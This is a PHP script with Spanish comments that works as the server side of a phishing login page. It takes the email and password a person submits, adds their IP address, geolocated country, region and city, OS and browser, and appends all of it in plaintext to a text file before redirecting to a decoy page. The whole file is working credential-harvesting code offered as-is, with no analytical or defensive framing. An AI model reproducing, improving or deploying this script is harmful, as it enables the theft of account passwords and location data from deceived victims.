<?php
// --- MODO DEPURACIÓN ---
// Estas dos líneas fuerzan a PHP a mostrar los errores en pantalla.
// Es CRUCIAL para encontrar el problema. NO USAR en un entorno real.
ini_set('display_errors', 1);
error_reporting(E_ALL);

// --- CONFIGURACIÓN ---
define('LOG_FILE', 'Porfa.txt'); 
define('TIMEZONE', 'America/Caracas');

// --- FUNCIONES AUXILIARES (Versión compatible con PHP antiguo) ---

function getOS($user_agent) {
    $os_platform = "Desconocido";
    $os_array = array(
        '/windows nt 10/i' => 'Windows 10',
        '/windows nt 6.3/i' => 'Windows 8.1',
        '/windows nt 6.2/i' => 'Windows 8',
        '/windows nt 6.1/i' => 'Windows 7',
        '/windows nt 6.0/i' => 'Windows Vista',
        '/windows nt 5.2/i' => 'Windows Server 2003/XP x64',
        '/windows nt 5.1/i' => 'Windows XP',
        '/windows xp/i' => 'Windows XP',
        '/windows nt 5.0/i' => 'Windows 2000',
        '/windows me/i' => 'Windows ME',
        '/win98/i' => 'Windows 98',
        '/win95/i' => 'Windows 95',
        '/win16/i' => 'Windows 3.11',
        '/macintosh|mac os x/i' => 'Mac OS X',
        '/mac_powerpc/i' => 'Mac OS 9',
        '/linux/i' => 'Linux',
        '/ubuntu/i' => 'Ubuntu',
        '/iphone/i' => 'iPhone',
        '/ipod/i' => 'iPod',
        '/ipad/i' => 'iPad',
        '/android/i' => 'Android',
        '/blackberry/i' => 'BlackBerry',
        '/webos/i' => 'Mobile'
    );
    foreach ($os_array as $regex => $value) {
        if (preg_match($regex, $user_agent)) {
            $os_platform = $value;
        }
    }
    return $os_platform;
}

function getBrowser($user_agent) {
    $browser = "Desconocido";
    $browser_array = array(
        '/msie/i' => 'Internet Explorer',
        '/trident/i' => 'Internet Explorer',
        '/edge/i' => 'Edge',
        '/firefox/i' => 'Firefox',
        '/safari/i' => 'Safari',
        '/chrome/i' => 'Chrome',
        '/opera/i' => 'Opera',
        '/netscape/i' => 'Netscape',
        '/maxthon/i' => 'Maxthon',
        '/konqueror/i' => 'Konqueror',
        '/mobile/i' => 'Handheld Browser'
    );
    foreach ($browser_array as $regex => $value) {
        if (preg_match($regex, $user_agent)) {
            $browser = $value;
        }
    }
    return $browser;
}

function getUserLocation($ip) {
    $location = array('country' => 'Desconocido', 'region' => 'Desconocido', 'city' => 'Desconocido');
    $url = "http://www.geoplugin.net/php.gp?ip=" . $ip;
    $data = @file_get_contents($url);
    if ($data !== false) {
        $meta = @unserialize($data);
        if (is_array($meta)) {
            $location['country'] = isset($meta['geoplugin_countryName']) ? $meta['geoplugin_countryName'] : 'Desconocido';
            $location['region'] = isset($meta['geoplugin_regionName']) ? $meta['geoplugin_regionName'] : 'Desconocido';
            $location['city'] = isset($meta['geoplugin_city']) ? $meta['geoplugin_city'] : 'Desconocido';
        }
    }
    return $location;
}

function logDataToFile($logFilePath, $data) {
    // Comprobación de permisos ANTES de intentar escribir
    $logDir = dirname($logFilePath);
    if (!is_dir($logDir)) {
        // El directorio no existe, intentamos crearlo (puede fallar por permisos)
        if (!mkdir($logDir, 0755, true)) {
            error_log("Error: No se pudo crear el directorio de logs: " . $logDir);
            return false;
        }
    }
    if (!is_writable($logDir)) {
        error_log("Error de permisos: El directorio no tiene permisos de escritura: " . $logDir);
        // Devolvemos un error específico para el usuario
        die("Error de configuración del servidor: El directorio de logs no tiene permisos de escritura. Contacta al administrador.");
    }

    $sanitizedData = array_map(function($item) {
        return str_replace(array("\r", "\n"), '', $item);
    }, $data);

    $logEntry = sprintf(
        "Email: %s | Password: %s | Fecha: %s | SO: %s | Navegador: %s | IP: %s | Ubicación: %s, %s, %s\n---\n",
        $sanitizedData['email'],
        $sanitizedData['password'],
        $sanitizedData['logDate'],
        $sanitizedData['os'],
        $sanitizedData['browser'],
        $sanitizedData['ip'],
        $sanitizedData['country'],
        $sanitizedData['region'],
        $sanitizedData['city']
    );

    $result = @file_put_contents($logFilePath, $logEntry, FILE_APPEND | LOCK_EX);
    return $result !== false;
}

// --- LÓGICA PRINCIPAL DEL SCRIPT ---

date_default_timezone_set(TIMEZONE);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!empty($_POST['usec']) && !empty($_POST['clave'])) {
        
        $userIP = $_SERVER['REMOTE_ADDR'];
        $userAgent = $_SERVER['HTTP_USER_AGENT'];
        $location = getUserLocation($userIP);

        $logData = array(
            'email'    => $_POST['usec'],
            'password' => $_POST['clave'],
            'logDate'  => date('Y-m-d H:i:s'),
            'os'       => getOS($userAgent),
            'browser'  => getBrowser($userAgent),
            'ip'       => $userIP,
            'country'  => $location['country'],
            'region'   => $location['region'],
            'city'     => $location['city']
        );

        if (logDataToFile(LOG_FILE, $logData)) {
            // Redirección simple y directa
            header("Location: testo.html");
            exit(); // Es crucial que exit() esté justo después de header()
        } else {
            // Este error ahora lo mostrará la función logDataToFile si es de permisos
            http_response_code(500);
            echo "Error interno del servidor. No se pudo guardar la información.";
        }
    } else {
        http_response_code(400);
        echo "Error: El email y la contraseña son obligatorios.";
    }
} else {
    http_response_code(405);
    echo "Error: Método de solicitud no permitido.";
}
?>